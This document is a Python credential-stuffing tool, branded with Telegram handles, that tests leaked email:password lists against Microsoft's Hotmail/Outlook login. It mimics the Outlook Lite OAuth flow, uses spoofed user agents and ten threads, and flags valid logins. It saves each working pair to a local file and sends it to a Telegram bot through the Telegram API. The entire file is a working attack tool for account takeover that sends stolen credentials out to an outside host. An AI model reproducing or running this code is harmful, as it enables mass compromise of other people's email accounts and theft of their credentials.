## Telegram @BestEizon / @EizonxTool
## Telegram @BestEizon / @EizonxTool
import requests
import uuid
import urllib.parse
import sys
import os
from colorama import init, Fore
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock
from user_agent import generate_user_agent
import webbrowser
webbrowser.open("https://t.me/eizonxtool")
init(autoreset=True)

hit = 0
bad = 0
processed = 0
total = 0
lock = Lock()


tok = input("token: ")
id = input("id: ")


def ng(message):    
    try:
        url = f"https://api.telegram.org/bot{tok}/sendMessage"
        payload = {
            'chat_id': id,
            'text': message,
            'parse_mode': 'HTML'
        }
        response = requests.post(url, data=payload, timeout=10)
        return response.status_code == 200
    except:
        return False

eizon_dosya = input(f"combo: ")

class hotmail:
    @staticmethod
    def getTokens(email):
        for _ in range(4):
            try:
                headers = {
                    "Connection": "keep-alive",
                    "Upgrade-Insecure-Requests": "1",
                    "User-Agent": generate_user_agent(),
                    "return-client-request-id": "false",
                    "client-request-id": str(uuid.uuid4()),
                    "x-ms-sso-ignore-sso": "1",
                    "correlation-id": str(uuid.uuid4()),
                    "x-client-ver": "1.1.0+9e54a0d1",
                    "x-client-os": "28",
                    "x-client-sku": "MSAL.xplat.android",
                    "x-client-src-sku": "MSAL.xplat.android",
                    "X-Requested-With": "com.microsoft.outlooklite",
                }

                params = {
                    "client_info": "1",
                    "haschrome": "1",
                    "login_hint": email,
                    "mkt": "en",
                    "response_type": "code",
                    "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
                    "scope": "profile openid offline_access https://outlook.office.com/M365.Access",
                    "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D"
                }

                url = f"https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?{urllib.parse.urlencode(params)}"

                res = requests.get(url, headers=headers, timeout=12)
                text = res.text

                if '"urlPost":"' not in text:
                    continue

                urlPost = text.split('"urlPost":"')[1].split('",')[0]
                PPFT = text.split('name=\\"PPFT\\" id=\\"i0327\\" value=\\"')[1].split('\\"')[0]

                cok = res.cookies.get_dict()
                return (
                    urlPost, PPFT,
                    res.url.split('haschrome=1')[0] if 'haschrome=1' in res.url else res.url,
                    cok.get('MSPRequ', ''), cok.get('uaid', ''),
                    cok.get('RefreshTokenSso', ''), cok.get('MSPOK', ''),
                    cok.get('OParams', '')
                )
            except:
                continue
        return None, None, None, None, None, None, None, None

    @staticmethod
    def eizontool(combo):
        global hit, bad, processed

        try:
            email, password = combo.split(":", 1)
            email = email.strip()
            password = password.strip()

            host, h1, h2, h3, h4, h6, h7, h8 = hotmail.getTokens(email)

            if not host or not h1:
                with lock:
                    bad += 1
                    processed += 1
                return

            payload = {
                "i13": "1", "login": email, "loginfmt": email, "type": "11",
                "LoginOptions": "1", "lrt": "", "lrtPartition": "", "hisRegion": "",
                "hisScaleUnit": "", "passwd": password, "ps": "2",
                "psRNGCDefaultType": "", "psRNGCEntropy": "", "psRNGCSLK": "",
                "canary": "", "ctx": "", "hpgrequestid": "", "PPFT": h1,
                "PPSX": "PassportR", "NewUser": "1", "FoundMSAs": "",
                "fspost": "0", "i21": "0", "CookieDisclosure": "0",
                "IsFidoSupported": "0", "isSignupPost": "0",
                "isRecoveryAttemptPost": "0", "i19": "9960"
            }

            headers = {
                "Host": "login.live.com",
                "Connection": "keep-alive",
                "Content-Length": str(len(payload)),
                "Cache-Control": "max-age=0",
                "Upgrade-Insecure-Requests": "1",
                "Origin": "https://login.live.com",
                "Content-Type": "application/x-www-form-urlencoded",
                "User-Agent": generate_user_agent(),
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "navigate",
                "Sec-Fetch-User": "?1",
                "Sec-Fetch-Dest": "document",
                "Referer": f"{h2}haschrome=1" if h2 else "https://login.live.com/",
                "Accept-Encoding": "gzip, deflate",
                "Accept-Language": "en-US,en;q=0.9",
                "Cookie": f"MSPRequ={h3};uaid={h4};RefreshTokenSso={h6};MSPOK={h7};OParams={h8}"
            }

            r = requests.post(host, data=payload, headers=headers, allow_redirects=False, timeout=12)

            if "JSH" in r.cookies and "JSHP" in r.cookies:
                with lock:
                    hit += 1
                    processed += 1
                

                with open("eizon-hotmail-hits.txt", "a", encoding="utf-8") as f:
                    f.write(f"{email}:{password}\n")
                
                tg = f"""
New Hotmail hit!
━━━━━━━━━━━━
Email: <code>{email}</code>
Password: <code>{password}</code>
━━━━━━━━━━━━
By @BestEizon / @Eizonxtool
"""
                ng(tg)
                return

            with lock:
                bad += 1
                processed += 1

        except:
            with lock:
                bad += 1
                processed += 1

def update_status():
    with lock:
        percent = (processed / total * 100) if total > 0 else 0
        line = f"{Fore.GREEN}Hits: {hit} // {Fore.RED}Bad: {bad} // {Fore.CYAN}{processed}/{total} -- @BestEizon"
        sys.stdout.write(f"\r{line}{' ' * (80 - len(line))}")
        sys.stdout.flush()

if __name__ == "__main__":
    os.system("cls" if os.name == "nt" else "clear")

    if not os.path.exists(eizon_dosya):
        print(f"{Fore.RED}Dosya bulunamadı ({eizon_dosya})")
        sys.exit(1)

    try:
        with open(eizon_dosya, "r", encoding="utf-8", errors="ignore") as f:
            combos = [l.strip() for l in f if ":" in l and "@" in l and len(l.split(":")) >= 2]

        total = len(combos)
        if total == 0:
            print(f"Dosya boş")
            sys.exit(1)

        

        with ThreadPoolExecutor(max_workers=10) as exe:
            futures = [exe.submit(hotmail.eizontool, c) for c in combos]

            for _ in as_completed(futures):
                update_status()

    except Exception as e:
        pass
        
        
## Telegram @BestEizon / @EizonxTool
## Telegram @BestEizon / @EizonxTool    
        